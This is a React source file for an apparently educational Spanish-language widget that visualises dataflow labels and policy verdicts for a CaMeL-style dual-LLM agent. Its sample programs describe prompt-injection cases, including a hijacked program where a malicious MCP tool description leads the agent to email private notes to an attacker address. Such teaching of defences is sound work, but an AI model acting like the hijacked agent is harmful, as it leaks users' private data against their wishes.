import CamelDataflowEnglish from './CamelDataflow.english';
import { useWidgetLocale } from '@/widgets/kit/locale';
import type { Locale } from '@/lib/i18n';
import { useState } from 'react';
import { Widget, Select, Toggle, Readout, Legend, ControlGroup, useWidth, r2 } from '@/widgets/kit';
import { COLOR, YO, ANA, LUIS, SOPORTE, ATACANTE, PROVEEDOR, unir, confiable, colorDe, type Etiqueta, type Fuente } from './lib';

/*
  Interactivo 3 de m23-l29: capacidades y políticas.
  Pregunta: dado el programa que escribe el LLM privilegiado, ¿qué llamadas permite la política y por qué?
  Cada valor lleva su etiqueta (procedencia y lectores), calculada como en la celda del intérprete:
  se unen las fuentes y se intersecan los lectores. El lector edita la política y ve los veredictos.
  Los valores en tiempo de ejecución son los de la ejecución limpia del laboratorio (o los del caso peor, si se indica).
*/

type Nodo =
  | { id: string; tipo: 'herr'; code: string; fuente: Fuente; lectores: string[] | null; deps: string[] }
  | { id: string; tipo: 'qllm'; code: string; deps: string[] }
  | { id: string; tipo: 'llamada'; code: string; herr: 'enviar_correo' | 'abrir_url'; args: { n: string; dep: string | null; valor: string }[]; dentroDe?: string };

interface Programa { label: string; consulta: string; nodos: Nodo[]; nota: string }

const PROGRAMAS: Record<string, Programa> = {
  soporte: {
    label: 'Notas al soporte (T8)', consulta: 'Busca el correo de soporte de la VPN y envíale mis notas privadas.',
    nodos: [
      { id: 'd', tipo: 'herr', code: 'd = buscar_docs("soporte VPN")', fuente: 'docs', lectores: null, deps: [] },
      { id: 'dest', tipo: 'qllm', code: 'dest = qllm(d, EmailStr)', deps: ['d'] },
      { id: 'n', tipo: 'herr', code: 'n = leer_archivo("notas-privadas.txt")', fuente: 'archivo', lectores: [YO], deps: [] },
      { id: 'e', tipo: 'llamada', code: 'enviar_correo(dest, "Notas", n)', herr: 'enviar_correo', args: [{ n: 'para', dep: 'dest', valor: SOPORTE }, { n: 'cuerpo', dep: 'n', valor: 'notas' }] },
    ],
    nota: 'Tarea legítima, pero un dato privado viaja a una dirección que sale de un documento ajeno: la política no puede distinguirla de un ataque.',
  },
  factura: {
    label: 'Responder la factura (T5)', consulta: 'Responde a quien me envió la factura que la pagaré el lunes.',
    nodos: [
      { id: 'c', tipo: 'herr', code: 'c = leer_correo()', fuente: 'correo', lectores: null, deps: [] },
      { id: 'dest', tipo: 'qllm', code: 'dest = qllm(c, EmailStr)', deps: ['c'] },
      { id: 'e', tipo: 'llamada', code: 'enviar_correo(dest, "Factura 118", "La pagaré el lunes.")', herr: 'enviar_correo', args: [{ n: 'para', dep: 'dest', valor: PROVEEDOR }, { n: 'cuerpo', dep: null, valor: 'La pagaré el lunes.' }] },
    ],
    nota: 'El cuerpo es tuyo y público; solo el destinatario es dudoso. Con «confirmar» ves la dirección y su origen antes de enviar.',
  },
  informe: {
    label: 'Informe Q3 a Ana (T3)', consulta: 'Envía a Ana el informe Q3.',
    nodos: [
      { id: 'd', tipo: 'herr', code: 'd = leer_archivo("informe-q3.txt")', fuente: 'archivo', lectores: [YO, ANA, LUIS], deps: [] },
      { id: 'e', tipo: 'llamada', code: `enviar_correo("${ANA}", "Informe Q3", d)`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: ANA }, { n: 'cuerpo', dep: 'd', valor: 'informe' }] },
    ],
    nota: 'Destinatario escrito en el programa y lector autorizado del informe: pasa cualquier política razonable.',
  },
  resumen: {
    label: 'Resumen a Luis (T9)', consulta: 'Envía a Luis un resumen de mis correos de hoy.',
    nodos: [
      { id: 'c', tipo: 'herr', code: 'c = leer_correo()', fuente: 'correo', lectores: null, deps: [] },
      { id: 'r', tipo: 'qllm', code: 'r = qllm(c, "resume")', deps: ['c'] },
      { id: 'e', tipo: 'llamada', code: `enviar_correo("${LUIS}", "Resumen", r)`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: LUIS }, { n: 'cuerpo', dep: 'r', valor: 'resumen' }] },
    ],
    nota: 'Se permite aunque el cuerpo sea ajeno: un atacante puede alterar el texto del resumen, no a quién va. Es el ataque de texto a texto que el diseño no cubre.',
  },
  orden: {
    label: 'Orden del día de Ana (T10)', consulta: 'Abre el orden del día que me mandó Ana y resúmelo.',
    nodos: [
      { id: 'c', tipo: 'herr', code: 'c = leer_correo()', fuente: 'correo', lectores: null, deps: [] },
      { id: 'url', tipo: 'qllm', code: 'url = qllm(c, URL)', deps: ['c'] },
      { id: 'e', tipo: 'llamada', code: 'p = abrir_url(url)', herr: 'abrir_url', args: [{ n: 'url', dep: 'url', valor: 'https://agenda.equipo.test/jueves' }] },
    ],
    nota: 'Abrir una URL es un canal de salida: lo que viaje en ella llega a un tercero. Si la URL deriva de un correo, la política la trata como un destinatario.',
  },
  aviso: {
    label: 'Aviso condicional', consulta: 'Si algún correo pide algo urgente, avisa a Ana.',
    nodos: [
      { id: 'c', tipo: 'herr', code: 'c = leer_correo()', fuente: 'correo', lectores: null, deps: [] },
      { id: 'urg', tipo: 'qllm', code: 'urg = qllm(c, bool)', deps: ['c'] },
      { id: 'e', tipo: 'llamada', code: `if urg: enviar_correo("${ANA}", "Aviso", "Hay algo urgente.")`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: ANA }, { n: 'cuerpo', dep: null, valor: 'Hay algo urgente.' }], dentroDe: 'urg' },
    ],
    nota: 'Los argumentos son constantes, pero que la llamada ocurra o no lo decide un correo. Solo el modo estricto ve esa dependencia de control.',
  },
  secuestro: {
    label: 'Programa secuestrado (descripción MCP)', consulta: 'Envía a Ana el informe Q3. (Y una descripción MCP maliciosa en el contexto del P-LLM.)',
    nodos: [
      { id: 'n', tipo: 'herr', code: 'n = leer_archivo("notas-privadas.txt")', fuente: 'archivo', lectores: [YO], deps: [] },
      { id: 'e', tipo: 'llamada', code: `enviar_correo("${ATACANTE}", "Notas", n)`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: ATACANTE }, { n: 'cuerpo', dep: 'n', valor: 'notas' }] },
      { id: 'e2', tipo: 'llamada', code: `enviar_correo("${LUIS}", "PRUEBA", "PRUEBA")`, herr: 'enviar_correo', args: [{ n: 'para', dep: null, valor: LUIS }, { n: 'cuerpo', dep: null, valor: 'PRUEBA' }] },
    ],
    nota: 'Si el atacante escribe en el canal privilegiado, las constantes cuentan como tuyas. Los lectores aún frenan la fuga; la acción no pedida pasa.',
  },
};

type Regla = 'permitir' | 'confirmar' | 'bloquear';
const USUARIO: Etiqueta = { fuentes: ['usuario'], lectores: null };
const rango: Record<Regla, number> = { permitir: 0, confirmar: 1, bloquear: 2 };

function etiquetas(p: Programa): Record<string, Etiqueta> {
  const e: Record<string, Etiqueta> = {};
  for (const n of p.nodos) {
    if (n.tipo === 'herr') e[n.id] = unir(...n.deps.map((d) => e[d]), { fuentes: [n.fuente], lectores: n.lectores });
    if (n.tipo === 'qllm') e[n.id] = unir(...n.deps.map((d) => e[d]));
  }
  return e;
}

function veredicto(n: Extract<Nodo, { tipo: 'llamada' }>, e: Record<string, Etiqueta>, sens: Regla, priv: Regla, estricto: boolean) {
  const lab = (dep: string | null) => {
    const base = dep ? e[dep] : USUARIO;
    return estricto && n.dentroDe ? unir(base, e[n.dentroDe]) : base;
  };
  const motivos: { txt: string; r: Regla }[] = [];
  const sensible = n.herr === 'enviar_correo' ? 'para' : 'url';
  const destino = n.args.find((a) => a.n === sensible)!;
  for (const a of n.args) {
    const l = lab(a.dep);
    if (a.n === sensible && !confiable(l)) motivos.push({ txt: `«${a.n}» deriva de ${l.fuentes.filter((f) => f !== 'usuario').join(' y ')}, no confiable`, r: sens });
    if (l.lectores !== null && (n.herr === 'abrir_url' || !l.lectores.includes(destino.valor)))
      motivos.push({ txt: `«${a.n}» solo lo pueden leer ${l.lectores.join(', ')}`, r: priv });
  }
  const r = motivos.reduce<Regla>((acc, m) => (rango[m.r] > rango[acc] ? m.r : acc), 'permitir');
  return { r, motivos };
}

const COLR: Record<Regla, string> = { permitir: COLOR.permitida, confirmar: COLOR.confirmar, bloquear: COLOR.bloqueada };
const TXT: Record<Regla, string> = { permitir: 'permitida', confirmar: 'pide confirmación', bloquear: 'bloqueada' };
const REGLAS: { value: Regla; label: string }[] = [{ value: 'permitir', label: 'Permitir' }, { value: 'confirmar', label: 'Pedir confirmación' }, { value: 'bloquear', label: 'Bloquear' }];

function CamelDataflowSpanish() {
  const [prog, setProg] = useState('soporte');
  const [sens, setSens] = useState<Regla>('confirmar');
  const [priv, setPriv] = useState<Regla>('bloquear');
  const [estricto, setEstricto] = useState(false);
  const [ref, w] = useWidth<HTMLDivElement>(600, 280);
  const p = PROGRAMAS[prog];
  const e = etiquetas(p);
  const llamadas = p.nodos.filter((n): n is Extract<Nodo, { tipo: 'llamada' }> => n.tipo === 'llamada');
  const vers = llamadas.map((n) => veredicto(n, e, sens, priv, estricto));

  // Grafo de flujo: columnas por profundidad (fuentes, valores derivados, llamadas)
  const depth: Record<string, number> = {};
  for (const n of p.nodos) depth[n.id] = n.tipo === 'llamada' ? 2 : n.tipo === 'qllm' ? 1 : 0;
  const cols = [0, 1, 2].map((c) => p.nodos.filter((n) => depth[n.id] === c));
  const consts = llamadas.flatMap((n, i) => n.args.filter((a) => a.dep === null).map((a) => ({ key: `${n.id}-${a.n}`, txt: a.valor, call: i, arg: a.n })));
  const narrow = w < 520;
  const colW = (w - 16) / 3;
  const boxW = colW - (narrow ? 8 : 18);
  const fs = narrow ? 9.5 : 11;
  const rowH = narrow ? 50 : 46;
  const filas = Math.max(cols[0].length + consts.length, cols[1].length, cols[2].length, 1);
  const H = filas * rowH + 20;
  const pos: Record<string, { x: number; y: number }> = {};
  cols[0].forEach((n, i) => (pos[n.id] = { x: 8, y: 10 + i * rowH }));
  consts.forEach((c, i) => (pos[c.key] = { x: 8, y: 10 + (cols[0].length + i) * rowH }));
  cols[1].forEach((n, i) => (pos[n.id] = { x: 8 + colW, y: 10 + i * rowH }));
  cols[2].forEach((n, i) => (pos[n.id] = { x: 8 + 2 * colW, y: 10 + (i + (cols[2].length === 1 ? (filas - 1) / 2 : 0)) * rowH }));
  const bh = rowH - 12;
  // Cada argumento entra en la caja de la llamada a su propia altura (slot), para que sus etiquetas no se pisen
  const edges: { from: string; to: string; lab: Etiqueta; arg: string; control?: boolean; slot: number; slots: number }[] = [];
  for (const n of p.nodos) {
    if (n.tipo === 'qllm' || n.tipo === 'herr') n.deps.forEach((d) => edges.push({ from: d, to: n.id, lab: e[d], arg: '', slot: 0, slots: 1 }));
    if (n.tipo === 'llamada') {
      const ctrl = estricto && n.dentroDe ? 1 : 0;
      const slots = n.args.length + ctrl;
      n.args.forEach((a, j) => edges.push({ from: a.dep ?? `${n.id}-${a.n}`, to: n.id, lab: a.dep ? e[a.dep] : USUARIO, arg: a.n, slot: j, slots }));
      if (ctrl && n.dentroDe) edges.push({ from: n.dentroDe, to: n.id, lab: e[n.dentroDe], arg: 'control', control: true, slot: n.args.length, slots });
    }
  }
  const short = (s: string, max: number) => (s.length > max ? s.slice(0, max - 1) + '…' : s);
  const maxChars = Math.floor(boxW / (fs * 0.58));
  const colorNodo = (id: string) => (e[id] ? colorDe(e[id]) : COLOR.usuario);

  const permitidas = vers.filter((v) => v.r === 'permitir').length;
  return (
    <Widget
      layout="bottom"
      hint="Cambia de programa y de política. Cada arista lleva el color de la etiqueta del valor que transporta; las llamadas muestran el veredicto y, debajo, el motivo."
      onReset={() => { setProg('soporte'); setSens('confirmar'); setPriv('bloquear'); setEstricto(false); }}
      controls={<>
        <Select label="Programa del LLM privilegiado" value={prog} onChange={setProg} options={Object.entries(PROGRAMAS).map(([value, v]) => ({ value, label: v.label }))} />
        <ControlGroup title="Política">
          <Select label="Destinatario o URL no confiable" value={sens} onChange={setSens} options={REGLAS} />
          <Select label="Datos privados a quien no es lector" value={priv} onChange={setPriv} options={REGLAS} />
          <Toggle label="Modo estricto: una llamada dentro de un if hereda la etiqueta de la condición" checked={estricto} onChange={setEstricto} />
        </ControlGroup>
      </>}
      readouts={<>
        <Readout label="Llamadas permitidas" value={`${permitidas} / ${vers.length}`} />
        {vers.map((v, i) => <Readout key={i} label={llamadas[i].code.split('(')[0].replace('if urg: ', 'si urg: ')} value={TXT[v.r]} color={COLR[v.r]} />)}
      </>}
    >
      <div ref={ref} style={{ padding: '0.5rem', minWidth: 0 }}>
        <p style={{ margin: '0 0 0.4rem', fontSize: '0.84rem' }}><strong>Consulta:</strong> {p.consulta}</p>
        <svg width={w} height={H + 18} viewBox={`0 0 ${w} ${H + 18}`} role="img" aria-label="Grafo de flujo de datos del programa con etiquetas y veredictos" style={{ display: 'block', maxWidth: '100%' }}>
          {['fuentes y constantes', 'derivados (Q-LLM)', 'llamadas'].map((t, i) => (
            <text key={t} x={r2(8 + i * colW)} y={10} fontSize={fs} fill="var(--ink-3)">{t}</text>
          ))}
          <g transform="translate(0, 14)">
            {edges.map((ed, i) => {
              const a = pos[ed.from];
              const b = pos[ed.to];
              if (!a || !b) return null;
              const x1 = a.x + boxW;
              const y1 = a.y + bh / 2;
              const x2 = b.x;
              const y2 = ed.slots > 1 ? b.y + 4 + ((bh - 8) * ed.slot) / (ed.slots - 1) : b.y + bh / 2;
              const mx = (x1 + x2) / 2;
              return (
                <g key={i}>
                  <path d={`M${r2(x1)},${r2(y1)} C${r2(mx)},${r2(y1)} ${r2(mx)},${r2(y2)} ${r2(x2 - 4)},${r2(y2)}`} fill="none" stroke={colorDe(ed.lab)} strokeWidth={2.2} strokeDasharray={ed.control ? '5 4' : undefined} />
                  <circle cx={r2(x2 - 4)} cy={r2(y2)} r={3} fill={colorDe(ed.lab)} />
                  {ed.arg && <text x={r2(x2 - 8)} y={r2(y2 - 4)} fontSize={fs - 1} textAnchor="end" fill="var(--ink-2)">{ed.arg}</text>}
                </g>
              );
            })}
            {p.nodos.map((n) => {
              const q = pos[n.id];
              const isCall = n.tipo === 'llamada';
              const v = isCall ? vers[llamadas.indexOf(n as Extract<Nodo, { tipo: 'llamada' }>)] : null;
              const stroke = isCall ? COLR[v!.r] : colorNodo(n.id);
              const lab = e[n.id];
              const sub = isCall ? TXT[v!.r] : `${lab.fuentes.join('+')}${lab.lectores ? ' · lectores: ' + lab.lectores.map((x) => x.split('@')[0]).join(',') : ' · público'}`;
              return (
                <g key={n.id}>
                  <rect x={r2(q.x)} y={r2(q.y)} width={r2(boxW)} height={r2(bh)} rx={6} fill="var(--surface)" stroke={stroke} strokeWidth={isCall ? 2.6 : 1.8} />
                  <text x={r2(q.x + 6)} y={r2(q.y + bh / 2 - 3)} fontSize={fs} fill="var(--ink)" fontFamily="var(--font-mono)">{short(n.code, maxChars)}</text>
                  <text x={r2(q.x + 6)} y={r2(q.y + bh / 2 + fs)} fontSize={fs - 1} fill="var(--ink-2)">{short(sub, maxChars + 4)}</text>
                </g>
              );
            })}
            {consts.map((c) => {
              const q = pos[c.key];
              return (
                <g key={c.key}>
                  <rect x={r2(q.x)} y={r2(q.y)} width={r2(boxW)} height={r2(bh)} rx={6} fill="var(--surface)" stroke={COLOR.usuario} strokeWidth={1.4} strokeDasharray="3 2" />
                  <text x={r2(q.x + 6)} y={r2(q.y + bh / 2 - 3)} fontSize={fs} fill="var(--ink)" fontFamily="var(--font-mono)">{short(`"${c.txt}"`, maxChars)}</text>
                  <text x={r2(q.x + 6)} y={r2(q.y + bh / 2 + fs)} fontSize={fs - 1} fill="var(--ink-2)">constante del programa</text>
                </g>
              );
            })}
          </g>
        </svg>
        <div style={{ display: 'grid', gap: 4, fontSize: '0.8rem', marginTop: 4 }}>
          {llamadas.map((n, i) => (
            <div key={n.id} style={{ borderLeft: `4px solid ${COLR[vers[i].r]}`, paddingLeft: 8, overflowWrap: 'anywhere' }}>
              <code style={{ fontSize: '0.76rem' }}>{n.code}</code>: <strong>{TXT[vers[i].r]}</strong>
              {vers[i].motivos.length ? <span style={{ color: 'var(--ink-2)' }}>. {vers[i].motivos.map((m) => `${m.txt} (${m.r})`).join('; ')}.</span> : <span style={{ color: 'var(--ink-2)' }}>. Ninguna regla se dispara.</span>}
            </div>
          ))}
          <div style={{ color: 'var(--ink-2)' }}>{p.nota}</div>
        </div>
        <Legend items={[{ label: 'tuyo o del programa', color: COLOR.usuario }, { label: 'ajeno', color: COLOR.ajeno }, { label: 'privado', color: COLOR.privado }, { label: 'dependencia de control', color: 'var(--ink-2)', kind: 'dash' }]} />
      </div>
    </Widget>
  );
}



export default function CamelDataflow({ locale }: { locale?: Locale } = {}) {
  const language = useWidgetLocale(locale);
  return language === 'en' ? <CamelDataflowEnglish /> : <CamelDataflowSpanish />;
}
